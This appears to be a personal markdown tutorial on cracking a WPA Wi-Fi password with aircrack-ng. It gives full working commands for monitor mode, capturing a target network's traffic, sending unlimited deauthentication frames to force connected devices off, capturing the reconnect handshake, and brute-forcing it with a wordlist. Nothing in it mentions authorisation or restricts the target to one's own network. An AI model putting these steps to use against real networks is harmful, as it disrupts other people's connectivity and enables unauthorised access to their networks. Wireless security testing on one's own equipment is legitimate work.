## Troubleshoot

```sh
wlan0mon is on channel 2, but the AP uses channel 11
```

hint: https://forum.aircrack-ng.org/index.php?topic=2114.0

## Steps

Check interfaces.
```sh
iwconfig
```

If you see `Mode:Managed`, switch it to Monitor mode.
```sh
sudo airmon-ng start wlan0
```

List available network. The previous command would change the interface from `wlan0` to `wlan0mon`.
```sh
sudo airodump-ng wlan0mon
```

Choose a network BSSID from the list (e.g. BE:FB:E4:24:69:7B).

Now we want to find out the devices currently connecting to the network.

```sh
sudo airodump-ng -c 6 -w MyTest -d BE:FB:E4:24:69:7B wlan0mon
```
- -c: channel
- -w: dump filename prefix (airodump dumps several files)
- -d: network device MAC address (BSSID)

_Note: the command above dumps several files at the current directory. You may want to choose where you run the program._

Then, you will probably see only the network device. Wait for other devices appear under STATION.

But if nothing appears for the STATION, it's possible no devices are connected to the network.

If you find one, grab the MAC address. We'll start deauthentication.

```sh
sudo aireplay-ng --deauth 0 -a BE:FB:E4:24:69:7B -c 86:40:CB:D5:FA:30 wlan0mon
```
- --deauth 0: Sends infinite deauthentication frames. 100: sends 100 frames.
- -a: Specifies the MAC address of the target access point.
- -c: Specifies the MAC address of the client (optional; if omitted, all connected clients will be targeted).

If you run without specifying the client MAC address (for -c flag), deauth applies to all clients.

---

The target device starts disconnecting. Wait for the device owner tries to reconnect to the network.

---
Let's check the dump files. If handshake occurred between target device and network device, the program should dump a `cap` file.

Open it with Wireshark.

```sh
Wireshark MyTest-04.cap
```
There could be a tons of data. They don't look to make sense, you can browse, filter the list with `eapol`*. We'll try to extract the password from this.

* _EAPOL (Extensible Authentication Protocol over LAN) is a network protocol that allows devices to authenticate when connecting to a network. It's part of the IEEE 802.1x standard and is used for access control in wired and wireless networks._

Now you need a wordlist or some sort: A text file that contains all popular passwords. We'll brute force the cap file with it.

```sh
sudo aircrack-ng MyTest-04.cap -w myWordList.txt
```
(Boom)